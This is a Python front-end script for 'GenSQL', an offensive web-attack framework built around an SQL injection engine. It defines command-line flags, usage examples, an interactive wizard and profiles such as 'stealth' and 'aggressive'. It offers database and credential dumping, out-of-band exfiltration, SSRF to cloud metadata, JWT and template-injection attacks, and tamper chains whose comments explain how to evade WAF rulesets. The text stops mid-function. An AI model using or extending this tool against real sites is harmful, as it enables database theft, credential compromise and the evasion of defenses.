#!/usr/bin/env python
"""
GenSQL v2.0.0 — Next-Generation Web Security Assessment Framework
Author  : Jeevraj

 ██████╗ ███████╗███╗   ██╗███████╗ ██████╗ ██╗
██╔════╝ ██╔════╝████╗  ██║██╔════╝██╔═══██╗██║
██║  ███╗█████╗  ██╔██╗ ██║███████╗██║   ██║██║
██║   ██║██╔══╝  ██║╚██╗██║╚════██║██║▄▄ ██║██║
╚██████╔╝███████╗██║ ╚████║███████║╚██████╔╝███████╗
 ╚═════╝ ╚══════╝╚═╝  ╚═══╝╚══════╝ ╚══▀▀═╝ ╚══════╝
"""
from __future__ import print_function

# Options _build_parser() defines. They reach the engine through cmdLineOptions,
# so they are stripped from argv first: the core parser must never see a name it
# does not know. -f and -t are stripped too, because gensql gives those letters
# different meanings than the engine does (flush-session, traffic-file).
_GENSQL_IMPLEMENTED_FLAGS = {
    "--ai-evade", "--api", "--auto-bypass",
    "--batch", "--bitwise", "--blind", "--bypass-code",
    "--chunk", "--cloud", "--columns", "--cookie",
    "--creds", "--cvss", "--dbms", "--dump",
    "--encode", "--evade", "--exploit", "--force-dump",
    "--form-data", "--graphql", "--grpc", "--harvest",
    "--header", "--help", "--hex",     "--js", "--jwt", "--level",
    "--live", "--live-port", "--mine", "--no-banner",
    "--nosql", "--nosql-type", "--oob", "--oob-host",
    "--oob-port", "--out", "--parallel", "--param",
    "--privesc", "--profile", "--provider", "--proxy",
    "--recon", "--report", "--report-json", "--resume",
    "--risk", "--shodan", "--speed",
    "--ssrf-meta", "--ssti", "--subdomains", "--table",
    "--tamper", "--target", "--technique", "--threads",
    "--verbose", "--version", "--wayback", "--wizard",
    "-f", "-t",
}

# Names kept only so an old command line does not crash: nothing implements
# them, so using one prints a warning instead of being silently ignored.
_GENSQL_UNIMPLEMENTED_FLAGS = {
    "--all-params", "--idor", "--idor-range", "--rotate-id",
    "--adv-dump", "--ai-assist", "--ai-learn", "--ai-top-payloads",
    "--ai-waf-bypass", "--async-engine", "--bypass-403", "--bypass-404",
    "--bypass-429", "--bypass-503", "--bypass-payload", "--bypass-url",
    "--chunked-bypass", "--cloud-provider", "--cloud-scan", "--cvss4",
    "--dashboard", "--dashboard-port", "--deep-recon", "--dump-all-tables",
    "--dump-bitwise", "--dump-blind", "--dump-chunk", "--dump-columns",
    "--dump-creds", "--dump-error", "--dump-hex", "--dump-output",
    "--dump-parallel", "--dump-resume", "--dump-table", "--dump-technique",
    "--dump-threads", "--dump-time", "--encoder-chain", "--exploit-chain",
    "--graphql-inject", "--graphql-introspect", "--grpc-inject", "--harvest-creds",
    "--http2", "--humanize", "--idor-scan", "--js-analysis",
    "--jwt-attack", "--jwt-bruteforce", "--lambda-cold-start", "--lateral-move",
    "--max-concurrent", "--mode", "--nosql-inject", "--oob-domain",
    "--oob-exfil", "--oob-http", "--oob-listen", "--param-mine",
    "--privesc-check", "--report-html", "--report-md", "--rotate-identity",
    "--shodan-key", "--ssrf-metadata", "--ssti-inject", "--subdomain-enum",
    "--swagger-url",
}


def _warn_unimplemented(flag):
    """Say plainly that an option exists in old docs but does nothing here."""
    message = "%s is not implemented in this build and was ignored" % flag
    try:
        warn(message)
    except Exception:
        sys.stderr.write("\n[!] %s\n" % message)


def _strip_gensql_args(argv):
    """Strip GenSQL-specific flags before the core engine sees argv."""
    clean = []
    i = 1
    while i < len(argv):
        a = argv[i]
        if a in _GENSQL_IMPLEMENTED_FLAGS:
            i += 1; continue
        if a in _GENSQL_UNIMPLEMENTED_FLAGS:
            _warn_unimplemented(a)
            i += 1; continue
        key = a.split("=")[0]
        if key in _GENSQL_UNIMPLEMENTED_FLAGS:
            _warn_unimplemented(key)
            i += 2; continue
        if key in _GENSQL_IMPLEMENTED_FLAGS:
            i += 1; continue
        # Map GenSQL aliases to core flags
        if a == "--target":
            i += 1  # skip the flag, next arg is handled below
            continue
        clean.append(a)
        i += 1
    return [argv[0]] + clean


# ─────────────────────────────────────────────────────────────────────────────
try:
    import sys, os, bdb, glob, inspect, json, logging, re
    import shutil, threading, time, traceback, warnings, argparse

    sys.dont_write_bytecode = True

    # Install GenSQL UI first — before ANY logging happens
    try:
        from lib.core.gensql_ui import install as _install_ui, C, info, warn, error, fatal, banner_line, success
        _install_ui()
        _UI_READY = True
    except Exception:
        _UI_READY = False
        C = type("C", (), {"RESET": "", "BOLD": "", "CYAN": "", "GREEN": "",
                            "YELLOW": "", "RED": "", "GRAY": "", "WHITE": ""})()
        def info(m): print("[ ~ ] " + m)
        def warn(m): print("[ ! ] " + m)
        def error(m): print("[ERR] " + m)
        def fatal(m): print("[!!!] " + m)
        def success(m): print("[ + ] " + m)
        def banner_line(t=""): print("  ── " + t)

    try:
        __import__("lib.utils.versioncheck")
    except ImportError:
        fatal("Run GenSQL from its root directory  →  cd GenSQL && python gensql.py")
        sys.exit(1)

    try: ResourceWarning
    except NameError: ResourceWarning = Warning

    if "--deprecations" not in sys.argv:
        warnings.filterwarnings(action="ignore", category=DeprecationWarning)
    warnings.filterwarnings(action="ignore", message="Python 2 is no longer supported")
    warnings.filterwarnings(action="ignore", message=".*was already imported", category=UserWarning)
    warnings.filterwarnings(action="ignore", category=UserWarning, module="psycopg2")
    warnings.filterwarnings(action="ignore", category=ResourceWarning)

    from lib.core.data import logger
    from lib.core.common import (checkPipedInput, codeIsModified, createGithubIssue,
        dataToStdout, filterNone, getDaysFromLastUpdate, getFileItems,
        getSafeExString, maskSensitiveData, openFile, setPaths,
        weAreFrozen, setColor, unhandledExceptionMessage)
    from lib.core.convert import getUnicode
    from lib.core.compat import LooseVersion, xrange
    from lib.core.data import cmdLineOptions, conf, kb
    from lib.core.datatype import OrderedSet
    from lib.core.enums import MKSTEMP_PREFIX
    from lib.core.exception import (GensqlBaseException, GensqlShellQuitException,
        GensqlSilentQuitException, GensqlUserQuitException)
    from lib.core.option import init, initOptions
    from lib.core.patch import dirtyPatches, resolveCrossReferences
    from lib.core.settings import (GIT_PAGE, LAST_UPDATE_NAGGING_DAYS,
        LEGAL_DISCLAIMER, THREAD_FINALIZATION_TIMEOUT,
        UNICODE_ENCODING, VERSION, JEEVSQL_BANNER, JEEVSQL_VERSION)
    from lib.parse.cmdline import cmdLineParser
    from lib.utils.crawler import crawl

except KeyboardInterrupt:
    print("\n  Aborted."); sys.exit(0)


# ── Safe module importer ──────────────────────────────────────────────────────
def _safe_import(mod, attr=None):
    try:
        m = __import__(mod, fromlist=[attr] if attr else [])
        return getattr(m, attr) if attr else m
    except Exception:
        return None

AIPayloadEngine = _safe_import("lib.core.ai_engine",                     "AIPayloadEngine")
AsyncScanEngine = _safe_import("lib.core.async_engine",                  "AsyncScanEngine")
AIWAFBypass     = _safe_import("lib.evasion.ai_waf_bypass",              "AIWAFBypass")
EncoderChain    = _safe_import("lib.evasion.encoder_chain",              "EncoderChain")
GraphQLInj      = _safe_import("lib.techniques.graphql.advanced_inject", "GraphQLInjector")
NoSQLInj        = _safe_import("lib.techniques.nosql.mongodb_inject",    "NoSQLInjector")
JWTAttacker     = _safe_import("lib.techniques.auth.jwt_advanced",       "JWTAttacker")
RESTInj         = _safe_import("lib.techniques.api.rest_inject",         "RESTAPIInjector")
GRPCInj         = _safe_import("lib.techniques.api.grpc_inject",         "GRPCInjector")
CloudInj        = _safe_import("lib.techniques.cloud.lambda_inject",     "CloudInjector")
AdvSSTI         = _safe_import("lib.techniques.ssti.advanced_ssti",      "AdvancedSSTI")
DeepRecon       = _safe_import("lib.recon.deep_recon",                   "DeepRecon")
ParamMiner      = _safe_import("lib.recon.param_miner",                  "ParamMiner")
ExploitChain    = _safe_import("lib.exploit.chain",                      "ExploitChain")
OOBExfil        = _safe_import("lib.exploit.oob",                        "OOBExfiltrator")
ReportEngine    = _safe_import("lib.report.report_engine",               "ReportEngine")
HTTPBypass      = _safe_import("lib.techniques.bypass.http_error_bypass","HTTPErrorBypass")
AdvDumpEngine   = _safe_import("lib.techniques.dump.advanced_dump",      "AdvancedDumpEngine")
SmartTamper     = _safe_import("lib.techniques.bypass.smart_tamper",     "SmartTamper")
HashIdentifier  = _safe_import("lib.techniques.dump.hash_cracker",       "HashIdentifier")

_MODULES = {
    "ai_engine":    AIPayloadEngine,  "async_engine":   AsyncScanEngine,
    "ai_waf_bypass":AIWAFBypass,      "encoder_chain":  EncoderChain,
    "graphql":      GraphQLInj,       "nosql":          NoSQLInj,
    "jwt":          JWTAttacker,      "rest_api":       RESTInj,
    "grpc":         GRPCInj,          "cloud":          CloudInj,
    "ssti":         AdvSSTI,          "recon":          DeepRecon,
    "param_mine":   ParamMiner,       "exploit_chain":  ExploitChain,
    "oob_exfil":    OOBExfil,         "reporting":      ReportEngine,
    "http_bypass":  HTTPBypass,       "adv_dump":       AdvDumpEngine,
    "smart_tamper": SmartTamper,      "hash_id":        HashIdentifier,
}
FEATURES = {k: v is not None for k, v in _MODULES.items()}


# ── Path helper ───────────────────────────────────────────────────────────────
def modulePath():
    try: _ = sys.executable if weAreFrozen() else __file__
    except NameError: _ = inspect.getsourcefile(modulePath)
    return getUnicode(os.path.dirname(os.path.realpath(_)),
                      encoding=sys.getfilesystemencoding() or UNICODE_ENCODING)

def checkEnvironment():
    try: os.path.isdir(modulePath())
    except UnicodeEncodeError:
        fatal("Non-ASCII path detected — move GenSQL to a plain ASCII directory")
        raise SystemExit


# ── Banner ────────────────────────────────────────────────────────────────────
def printBanner(no_banner=False):
    if no_banner:
        return
    raw = JEEVSQL_BANNER
    raw = re.sub(r"(?im).*built on gensql.*\n?", "", raw)
    dataToStdout(raw, forceOutput=True)

    loaded  = [k for k, v in FEATURES.items() if v]
    missing = [k for k, v in FEATURES.items() if not v]

    dataToStdout(
        C.GREEN + "  [+] " + C.GRAY + "Loaded  : " + C.GREEN
        + ", ".join(loaded) + C.RESET + "\n", forceOutput=True)
    if missing:
        dataToStdout(
            C.YELLOW + "  [-] " + C.GRAY + "Optional: " + C.YELLOW
            + ", ".join(missing) + C.RESET + "\n", forceOutput=True)
    dataToStdout("\n", forceOutput=True)


# ─────────────────────────────────────────────────────────────────────────────
# SUBCOMMAND: scan
# ─────────────────────────────────────────────────────────────────────────────
SCAN_HELP = """
  EXAMPLES
  ─────────────────────────────────────────────────────────
  Basic scan:
    gensql scan -t https://site.com/page?id=1

  Detect injection with WAF evasion:
    gensql scan -t https://site.com/page?id=1 --evade --level 3

  POST parameter scan:
    gensql scan -t https://site.com/login -f "user=admin&pass=x"

  Scan with tamper chain:
    gensql scan -t https://site.com/page?id=1 --tamper hex,space

  Scan all parameters:
    gensql scan -t https://site.com/page?id=1&cat=2 --level 2
"""

DUMP_HELP = """
  EXAMPLES
  ─────────────────────────────────────────────────────────
  Auto dump everything:
    gensql dump -t https://site.com/page?id=1

  Dump specific table:
    gensql dump -t https://site.com/page?id=1 --table users

  Dump with hex encoding (bypass string WAF):
    gensql dump -t https://site.com/page?id=1 --hex

  Dump credentials only:
    gensql dump -t https://site.com/page?id=1 --creds

  Parallel dump (fastest):
    gensql dump -t https://site.com/page?id=1 --parallel --threads 8

  Export to HTML:
    gensql dump -t https://site.com/page?id=1 --out dump.html
"""

BYPASS_HELP = """
  EXAMPLES
  ─────────────────────────────────────────────────────────
  Test all bypass techniques on a 403:
    gensql bypass -t https://site.com/admin

  Bypass a 429 rate limit:
    gensql bypass -t https://site.com/api --code 429

  Run bypass then scan:
    gensql bypass -t https://site.com/admin --then-scan
"""

RECON_HELP = """
  EXAMPLES
  ─────────────────────────────────────────────────────────
  Full OSINT recon:
    gensql recon -t https://site.com

  Mine parameters from Wayback Machine:
    gensql recon -t https://site.com --wayback

  Enumerate subdomains + endpoints:
    gensql recon -t https://site.com --subdomains --js
"""


# ── Argument parser ───────────────────────────────────────────────────────────
def _build_parser():
    """Build the GenSQL argument parser — completely different from gensql."""

    p = argparse.ArgumentParser(
        prog="gensql",
        description=(
            C.CYAN + C.BOLD + "GenSQL v2.0.0" + C.RESET
            + " — Next-Generation Web Security Assessment Framework\n"
            + "  by Jeevraj\n\n"
            + "  Use a subcommand or pass flags directly:\n"
            + C.YELLOW + "    gensql scan    " + C.GRAY + "— inject & enumerate\n" + C.RESET
            + C.YELLOW + "    gensql dump    " + C.GRAY + "— extract database data\n" + C.RESET
            + C.YELLOW + "    gensql bypass  " + C.GRAY + "— bypass 403/404/429/503\n" + C.RESET
            + C.YELLOW + "    gensql recon   " + C.GRAY + "— OSINT & discovery\n" + C.RESET
            + C.YELLOW + "    gensql wizard  " + C.GRAY + "— interactive guided mode\n" + C.RESET
        ),
        add_help=False,
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "ENGINE OPTIONS NOT LISTED ABOVE (all supported):\n"
            "  --data  --dbs  --tables  --schema  --current-db  --current-user\n"
            "  --passwords  --dump-all  --os-shell  --os-pwn  --tor  --check-tor\n"
            "  --random-agent  --flush-session  --sql-query  --search\n"
            "  Run 'gensql.py -hh' for the full engine option list.\n"
        ),
    )

    # ── Target ───────────────────────────────────────────────────────────────
    g_tgt = p.add_argument_group(C.BOLD + "TARGET" + C.RESET)
    g_tgt.add_argument("-t", "--target", dest="target", metavar="URL",
        help="Target URL  (e.g. https://site.com/page?id=1)")
    g_tgt.add_argument("-u",             dest="target",  # keep -u as alias
        help=argparse.SUPPRESS)
    g_tgt.add_argument("-f", "--form-data", dest="form_data", metavar="DATA",
        help="POST form data  (e.g. 'user=x&pass=y')")
    g_tgt.add_argument("-H", "--header", dest="extra_headers", action="append",
        metavar="HEADER", help="Extra HTTP header  (can repeat)")
    g_tgt.add_argument("--cookie",       dest="cookie", metavar="COOKIE",
        help="Cookie string")
    g_tgt.add_argument("--proxy",        dest="proxy",  metavar="PROXY",
        help="HTTP/SOCKS proxy  (e.g. http://127.0.0.1:8080)")

    # ── Scan behaviour ────────────────────────────────────────────────────────
    g_scan = p.add_argument_group(C.BOLD + "SCAN BEHAVIOUR" + C.RESET)
    g_scan.add_argument("--level",     type=int, default=1, choices=range(1, 6),
        metavar="1-5",  help="Test depth  1=basic  5=exhaustive  (default: 1)")
    g_scan.add_argument("--risk",      type=int, default=1, choices=range(1, 4),
        metavar="1-3",  help="Risk level  1=safe  3=heavy  (default: 1)")
    g_scan.add_argument("--speed",     choices=["slow", "normal", "fast", "turbo"],
        default="normal", help="Request speed preset  (default: normal)")
    g_scan.add_argument("-p", "--param", dest="param", metavar="PARAM",
        help="Force-test this parameter")
    g_scan.add_argument("--dbms",      dest="dbms",   metavar="DBMS",
        help="Force DBMS  (mysql/pgsql/mssql/oracle/sqlite)")
    g_scan.add_argument("--technique", dest="technique", metavar="BEUQT",
        help="Injection techniques  (B=blind E=error U=union Q=stacked T=time)")
    g_scan.add_argument("--tamper",    dest="tamper", metavar="LIST",
        help="Tamper scripts  e.g. hex,space,rand  (or 'auto' for AI selection)")

    # ── WAF & Bypass ─────────────────────────────────────────────────────────
    g_waf = p.add_argument_group(C.BOLD + "WAF & BYPASS" + C.RESET)
    g_waf.add_argument("--evade",         action="store_true",
        help="Full WAF evasion mode  (auto-selects best tampers)")
    g_waf.add_argument("--auto-bypass",   action="store_true",
        help="Auto-bypass HTTP 403/404/429/503 before scanning")
    g_waf.add_argument("--bypass-code",   type=int, metavar="CODE",
        help="Specific HTTP error code to bypass")
    g_waf.add_argument("--ai-evade",      action="store_true",
        help="AI-powered evasion  (offline, no API)")
    g_waf.add_argument("--encode",        dest="encoder_chain", metavar="CHAIN",
        help="Encoder chain  e.g. url,base64,hex")

    # ── Dump ─────────────────────────────────────────────────────────────────
    g_dump = p.add_argument_group(C.BOLD + "DUMP" + C.RESET)
    g_dump.add_argument("--dump",        action="store_true",
        help="Dump the entire database (auto technique)")
    g_dump.add_argument("--creds",       action="store_true",
        help="Dump credential tables  (users/passwords/hashes)")
    g_dump.add_argument("--table",       metavar="TABLE",
        help="Dump a specific table")
    g_dump.add_argument("--columns",     metavar="COLS",
        help="Comma-separated columns to dump")
    g_dump.add_argument("--hex",         action="store_true",
        help="Hex-encode dump  (bypass string WAF filters)")
    g_dump.add_argument("--blind",       action="store_true",
        help="Binary-search blind extraction  (50%% fewer requests)")
    g_dump.add_argument("--bitwise",     action="store_true",
        help="Bitwise extraction  (8 requests/char, fastest blind)")
    g_dump.add_argument("--parallel",    action="store_true",
        help="Dump multiple tables in parallel")
    g_dump.add_argument("--threads",     type=int, default=4, metavar="N",
        help="Parallel dump threads  (default: 4)")
    g_dump.add_argument("--chunk",       type=int, default=50, metavar="N",
        help="Rows per chunk  (default: 50)")
    g_dump.add_argument("--resume",      action="store_true",
        help="Resume an interrupted dump")
    g_dump.add_argument("--out",         metavar="FILE",
        help="Export to file  (.html/.json/.csv/.sql auto-detected)")
    g_dump.add_argument("--force-dump",  action="store_true",
        help="Dump without waiting for injection confirmation")

    # ── Modern injection surfaces ──────────────────────────────────────────────
    g_mod = p.add_argument_group(C.BOLD + "MODERN SURFACES" + C.RESET)
    g_mod.add_argument("--graphql",    action="store_true",
        help="GraphQL injection  (batch/alias/introspect/fragment)")
    g_mod.add_argument("--nosql",      action="store_true",
        help="NoSQL injection  (MongoDB/CouchDB/Redis)")
    g_mod.add_argument("--nosql-type", default="mongodb", metavar="TYPE")
    g_mod.add_argument("--jwt",        action="store_true",
        help="JWT attacks  (alg:none/RS256-HS256/kid-SQLi/bruteforce)")
    g_mod.add_argument("--grpc",       action="store_true",
        help="gRPC-Web proto field injection")
    g_mod.add_argument("--ssti",       action="store_true",
        help="SSTI detection + auto RCE chain")
    g_mod.add_argument("--api",        dest="swagger_url", metavar="SPEC",
        help="Swagger/OpenAPI spec URL for guided API scan")

    # ── Cloud ─────────────────────────────────────────────────────────────────
    g_cloud = p.add_argument_group(C.BOLD + "CLOUD" + C.RESET)
    g_cloud.add_argument("--cloud",    action="store_true",
        help="Cloud/serverless injection  (AWS/Azure/GCP)")
    g_cloud.add_argument("--provider", default="auto", metavar="PROVIDER")
    g_cloud.add_argument("--ssrf-meta",action="store_true",
        help="SSRF → cloud metadata  (169.254.169.254)")

    # ── Recon ─────────────────────────────────────────────────────────────────
    g_recon = p.add_argument_group(C.BOLD + "RECON" + C.RESET)
    g_recon.add_argument("--recon",      action="store_true",
        help="Deep OSINT recon  (crt.sh / Wayback / JS analysis)")
    g_recon.add_argument("--wayback",    action="store_true",
        help="Mine params from Wayback Machine")
    g_recon.add_argument("--js",         action="store_true",
        help="Extract endpoints from JavaScript files")
    g_recon.add_argument("--subdomains", action="store_true",
        help="Enumerate subdomains via certificate transparency")
    g_recon.add_argument("--mine",       action="store_true",
        help="Parameter mining  (1000+ built-in names)")
    g_recon.add_argument("--shodan",     metavar="KEY",
        help="Shodan API key for extended recon")

    # ── Post-Exploit ──────────────────────────────────────────────────────────
    g_post = p.add_argument_group(C.BOLD + "POST-EXPLOITATION" + C.RESET)
    g_post.add_argument("--exploit",   action="store_true",
        help="Post-exploitation: read credential files through the injection and check privileges (does not upload a webshell or run OS commands)")
    g_post.add_argument("--harvest",   action="store_true",
        help="Extract and identify credential hashes")
    g_post.add_argument("--privesc",   action="store_true",
        help="Check DB privilege escalation paths")
    g_post.add_argument("--oob",       action="store_true",
        help="Out-of-band DNS/HTTP data exfiltration")
    g_post.add_argument("--oob-host",  metavar="DOMAIN")
    g_post.add_argument("--oob-port",  type=int, default=0, metavar="PORT")

    # ── Reports ───────────────────────────────────────────────────────────────
    g_rep = p.add_argument_group(C.BOLD + "REPORTS" + C.RESET)
    g_rep.add_argument("--report",  metavar="FILE",
        help="Save HTML report  (dark theme, CVSS 4.0)")
    g_rep.add_argument("--report-json", metavar="FILE",
        help="Save JSON report")
    g_rep.add_argument("--cvss",    action="store_true",
        help="Include CVSS 4.0 scores")
    g_rep.add_argument("--live",    action="store_true",
        help="Real-time web dashboard  (http://localhost:7474)")
    g_rep.add_argument("--live-port", type=int, default=7474, metavar="PORT")

    # ── Profiles ──────────────────────────────────────────────────────────────
    g_prof = p.add_argument_group(C.BOLD + "PROFILES & MODE" + C.RESET)
    g_prof.add_argument("--profile", metavar="PROFILE",
        help="Preset: stealth|api|cloud|pentest|aggressive|dump")
    g_prof.add_argument("--wizard",  action="store_true",
        help="Interactive guided wizard")
    g_prof.add_argument("--batch",   action="store_true",
        help="Non-interactive  (auto-answer all prompts)")
    g_prof.add_argument("--verbose", "-v", action="store_true",
        help="Verbose output")
    g_prof.add_argument("--no-banner", action="store_true",
        help="Skip the ASCII banner")
    g_prof.add_argument("--version",   action="store_true",
        help="Show version and exit")
    g_prof.add_argument("-h", "--help", action="help",
        help="Show this help and exit")

    return p


def _parse_args(argv=None):
    """Parse GenSQL arguments."""
    p = _build_parser()
    a, _ = p.parse_known_args(argv)
    return a, p


# ── Profile presets ───────────────────────────────────────────────────────────
def _apply_profile(name, o):
    profiles = {
        "stealth": dict(evade=True, ai_evade=True,
                        speed="slow", level=2, risk=1),
        "api":     dict(graphql=True, nosql=True, jwt=True, grpc=True,
                        mine=True, ai_evade=True),
        "cloud":   dict(cloud=True, ssrf_meta=True, recon=True, ai_evade=True),
        "pentest": dict(ai_evade=True, evade=True, recon=True, graphql=True,
                        nosql=True, jwt=True, ssti=True, exploit=True,
                        harvest=True, privesc=True, cvss=True,
                        auto_bypass=True, dump=True,
                        report="gensql_report.html", report_json="gensql_report.json",
                        level=4, risk=2),
        "aggressive": dict(ai_evade=True, evade=True, graphql=True, nosql=True,
                           jwt=True, ssti=True, exploit=True, harvest=True,
                           oob=True, auto_bypass=True, dump=True,
                           hex=True, parallel=True, level=5, risk=3,
                           speed="turbo"),
        "dump":    dict(dump=True, creds=True, hex=True, parallel=True,
                        auto_bypass=True, ai_evade=True,
                        out="gensql_dump.html"),
    }
    p = profiles.get(name.lower(), {})
    if not p:
        warn("Unknown profile %r — use: stealth|api|cloud|pentest|aggressive|dump" % name)
        return
    for k, v in p.items():
        setattr(o, k, v)
    info("Profile [%s] loaded — %d settings applied" % (name, len(p)))


# ── Subcommand router ─────────────────────────────────────────────────────────
def _subcommand_translate(argv):
    """
    Detect if first arg is a GenSQL subcommand and translate it to flags.
    gensql scan -t URL  →  gensql.py -t URL
    gensql dump -t URL  →  gensql.py -t URL --dump
    gensql bypass -t URL  →  gensql.py -t URL --auto-bypass --bypass-url URL
    gensql recon -t URL  →  gensql.py -t URL --recon --mine --wayback
    gensql wizard       →  gensql.py --wizard
    """
    if len(argv) < 2:
        return argv

    sub = argv[1].lower()
    rest = argv[2:]

    # Handle -t / --target → -u translation
    def _remap(args):
        new = []
        i = 0
        while i < len(args):
            if args[i] in ("-t", "--target") and i + 1 < len(args):
                new += ["-u", args[i + 1]]
                i += 2
            elif args[i].startswith("--target="):
                new += ["-u", args[i].split("=", 1)[1]]
                i += 1
            else:
                new.append(args[i])
                i += 1
        return new

    SUBCMDS = {
        "scan":   [],
        "dump":   ["--dump", "--creds"],
        "bypass": ["--auto-bypass"],
        "recon":  ["--recon", "--wayback", "--js", "--mine"],
        "wizard": ["--wizard"],
        "help":   ["-h"],
    }

    if sub in SUBCMDS:
        return [argv[0]] + SUBCMDS[sub] + _remap(rest)

    # Not a subcommand — but still remap -t → -u
    return [argv[0]] + _remap(argv[1:])


# ── Interactive wizard ────────────────────────────────────────────────────────
def _wizard():
    print()
    banner_line("GenSQL Wizard")
    print()

    try:
        target = input(C.YELLOW + "  Target URL" + C.GRAY + "  : " + C.WHITE).strip()
        print(C.RESET, end="")
    except (EOFError, KeyboardInterrupt):
        print(); return None

    if not target:
        warn("No URL provided"); return None
    if not re.match(r"(?i)https?://", target):
        target = "http://" + target

    print()
    print(C.GRAY + "  " + "─" * 50)
    print(C.BOLD + "  Scan goal:" + C.RESET)
    goals = [
        ("1", "dump",       "Extract all database data  [fastest]"),
        ("2", "pentest",    "Full pentest  (scan + exploit + report)  [default]"),
        ("3", "stealth",    "Stealth  (evade WAF/IDS, slow)"),
        ("4", "api",        "API targets  (REST/GraphQL/JWT/gRPC)"),
        ("5", "cloud",      "Cloud/Serverless  (AWS/Azure/GCP)"),
        ("6", "aggressive", "Aggressive  (everything at full speed)"),
    ]
    for n, _, desc in goals:
        print(C.YELLOW + "    %s" % n + C.GRAY + ")  " + C.WHITE + desc + C.RESET)
    print()

    try:
        c = input(C.YELLOW + "  Goal [1-6, default=2]: " + C.WHITE).strip() or "2"
        print(C.RESET, end="")
    except (EOFError, KeyboardInterrupt):
        print(); return None

    prof = dict((n, p) for n, p, _ in goals).get(c, "pentest")

    print()
    opts = []
    try:
        for question, flag in [
            ("Bypass WAF / firewalls?   [Y/n]: ", "--auto-bypass"),
            ("Use AI evasion?           [Y/n]: ", "--ai-evade"),
            ("Generate HTML report?     [Y/n]: ", "--report gensql_report.html"),
            ("Start live dashboard?     [y/N]: ", None),
        ]:
            ans = input(C.GRAY + "  " + question + C.WHITE).strip().lower()
            print(C.RESET, end="")
            if flag and ans not in ("n", "no", ""):
                opts += flag.split()
            elif flag is None and ans in ("y", "yes"):
                opts.append("--live")
    except (EOFError, KeyboardInterrupt):
        print()

    extra = ["-u", target, "--profile", prof, "--batch"] + opts
    print()
    info("Launching: %s  profile=%s" % (target, prof))
    return extra


# ── Map GenSQL args → core engine flags ───────────────────────────────────────
def _map_to_core_flags(o):
    """
    Translate GenSQL parsed args into sys.argv flags that the core engine
    understands, appended to sys.argv before _strip_gensql_args runs.
    """
    extras = []

    # Speed presets → delay + concurrent
    # Note: gensql's max threads is 10 (beyond that it warns)
    speed_map = {"slow": ("3", None), "normal": (None, None),
                 "fast": ("0", "5"), "turbo": ("0", "10")}
    if hasattr(o, "speed") and o.speed in speed_map:
        delay, thr = speed_map[o.speed]
        if delay and delay != "0":
            extras += ["--delay", delay]
        if thr:
            extras += ["--threads", thr]

    # level/risk
    if getattr(o, "level", 1) > 1:
        extras += ["--level", str(o.level)]
    if getattr(o, "risk", 1) > 1:
        extras += ["--risk", str(o.risk)]

    # Param
    if getattr(o, "param", None):
        extras += ["-p", o.param]

    # DBMS override
    if getattr(o, "dbms", None):
        extras += ["--dbms", o.dbms]

    # Technique
    if getattr(o, "technique", None):
        extras += ["--technique", o.technique]

    # Dump, table, columns
    if getattr(o, "dump", False):
        extras += ["--dump"]
    if getattr(o, "table", None):
        extras += ["-T", o.table]
    if getattr(o, "columns", None):
        extras += ["-C", o.columns]

    # Tamper — translate 'hex,space,rand' → actual script names
    tamper_aliases = {
        "hex":    "charencode",
        "space":  "space2comment",
        "rand":   "randomcase",
        "case":   "randomcase",
        "base64": "base64encode",
        "plus":   "plus2concat",
    }
    if getattr(o, "tamper", None):
        if o.tamper == "auto":
            # boolbitwise leads: it drops the AND/OR keyword and introduces no
            # comment sequence at all, so it survives rulesets that flag any
            # bare /*, -- or # on sight (verified: space2comment/cloudflarebypass/
            # ai_mutate do not survive that check). It's a DBMS-gated no-op
            # outside MySQL/SQLite, so it's always safe to list first.
            # between/equaltolike/greatest are comment-free fallbacks for the
            # comparison operators themselves.
            # Order matters: tamper scripts chain linearly (each runs on the
            # previous one's output, not as a fallback alternative), and
            # 'between' itself introduces a fresh literal "AND" (BETWEEN x AND
            # y) as part of its own rewrite. boolbitwise must run LAST so it
            # mops that back up; charunicodeencode would hide the literal
            # "AND"/"OR" text from boolbitwise's matcher if run first, so it
            # comes after boolbitwise instead.
            extras += ["--tamper", "between,equaltolike,greatest,boolbitwise,charunicodeencode"]
        else:
            scripts = []
            for t in o.tamper.split(","):
                scripts.append(tamper_aliases.get(t.strip().lower(), t.strip()))
            extras += ["--tamper", ",".join(scripts)]
    elif getattr(o, "evade", False):
        # Default evasion chain. Deliberately comment-free end to end: mixing
        # in space2comment/randomcase/charencode here would reintroduce the
        # exact "/*|--|#" signature this chain exists to avoid, since tamper
        # scripts chain linearly rather than acting as fallback alternatives -
        # there's no way to say "only use these if the clean chain is
        # blocked" within a single --tamper list. For a weaker, non-managed
        # WAF where legacy obfuscation is still enough, pass those scripts
        # explicitly with --tamper instead of --evade.
        extras += ["--tamper", "between,equaltolike,boolbitwise"]

    # Form data → -d
    if getattr(o, "form_data", None):
        extras += ["-d", o.form_data]

    # Cookie
    if getattr(o, "cookie", None):
        extras += ["--cookie", o.cookie]

    # Proxy
    if getattr(o, "proxy", None):
        extras += ["--proxy", o.proxy]

    # Extra headers
    for hdr in (getattr(o, "extra_headers", None) or []):
        extras += ["-H", hdr]

    # Random-agent when evading
    if getattr(o, "evade", False) or getattr(o, "ai_evade", False):
        extras += ["--random-agent"]

    # Non-SQL injection engines: --ssti/--graphql/--nosql/--jwt are real core-engine
    # flags (lib/parse/cmdline.py's "nonsql" group) that controller.py dispatches to
    # lib/techniques/*/inject.py. They are also listed in _GENSQL_IMPLEMENTED_FLAGS so
    # _strip_gensql_args() removes them from argv before the core parser ever runs -
    # without being re-added here, conf.ssti/conf.graphql/conf.nosql/conf.jwt stay
    # False no matter what the user typed, _init_modules() prints the "... active"
    # banner and builds the (cosmetic) Adv*/*Inj wrapper objects, nobody ever calls
    # them, and the scan silently falls through to the plain SQL injection engine
    # instead of the real, dedicated one. This loop is what actually turns the flag on.
    for _flag_name, _flag_text in (
        ("ssti", "--ssti"), ("graphql", "--graphql"),
        ("nosql", "--nosql"), ("jwt", "--jwt"),
    ):
        if getattr(o, _flag_name, False):
            extras += [_flag_text]

    # batch
    if getattr(o, "batch", False):
        extras += ["--batch"]

    # verbose
    if getattr(o, "verbose", False):
        extras += ["-v", "3"]

    # target -u
    if getattr(o, "target", None) and "-u" not in sys.argv:
        extras += ["-u", o.target]

    return extras


# ── Bypass standalone mode ────────────────────────────────────────────────────
def _run_standalone_bypass(o):
    """Run bypass engine standalone when no scan target is needed."""
    if not HTTPBypass:
        warn("HTTP bypass module not loaded"); return

    target = getattr(o, "target", None)
    if not target:
        warn("Specify --target URL"); return

